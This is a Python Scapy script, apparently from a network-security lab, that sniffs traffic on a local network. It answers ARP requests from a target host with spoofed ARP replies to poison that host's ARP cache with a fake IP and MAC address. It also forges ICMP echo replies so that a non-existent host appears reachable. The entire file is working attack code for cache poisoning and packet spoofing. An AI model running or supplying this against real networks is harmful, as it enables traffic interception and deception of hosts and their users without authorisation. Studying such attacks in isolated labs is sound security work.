#!/usr/bin/python3

from scapy.all import *

TARGET_IP = "10.9.0.5"  # Target will poison this machine arp cache
TARGET_MAC = "08:00:27:84:5e:b9"  # Target will poison this machine arp cache
FAKE_IP = "10.9.0.89"
FAKE_MAC = "aa:bb:cc:dd:ee:00"


def sniff_poison_spoof(packet):

    if ARP in packet:
        print("SENDING SPOOFED ARP REPLY MESSAGE.....")
        ether = Ether()
        ether.dst = TARGET_MAC
        ether.src = FAKE_MAC

        arp = ARP()
        arp.psrc = FAKE_IP  # source IP
        arp.hwsrc = FAKE_MAC  # source MAC
        arp.pdst = TARGET_IP
        arp.hwdst = TARGET_MAC
        arp.op = 2  # ARP reply
        frame = ether / arp
        sendp(frame)
        print("ARP Cache Poison Complete!!!!")

    if ICMP in packet:

        src = packet[IP].src
        dst = packet[IP].dst
        id = packet[ICMP].id
        seq = packet[ICMP].seq
        ttl = packet[IP].ttl
        load = packet[ICMP].load

        # Create IP header by swapping source and destination ip address from sniffed packet
        ip = IP(src=dst, dst=src)

        # Create ICMP header with same id and seq but type = 0 (ICMP Echo Reply)
        icmp = ICMP(type=0, id=id, seq=seq)
        raw_data = load

        # Construct newpacket and send it
        newpacket = ip / icmp / raw_data
        send(newpacket, verbose=0)

        print(
            "send {} bytes to {}: icmp_seq={} ttl={}".format(len(load), dst, seq, ttl)
        )


# filter = f"(arp and arp.opcode == 1 and arp.dst.proto_ipv4 == {FAKE_IP} and arp.src.proto_ipv4 == {TARGET_IP}) or (icmp and not icmp[0] == 0)"
filter = f"(arp and src host {TARGET_IP} and dst host {FAKE_IP}) or (icmp and not icmp[0] == 0)"
print(filter)
pkt = sniff(
    filter=filter,
    prn=sniff_poison_spoof,
)
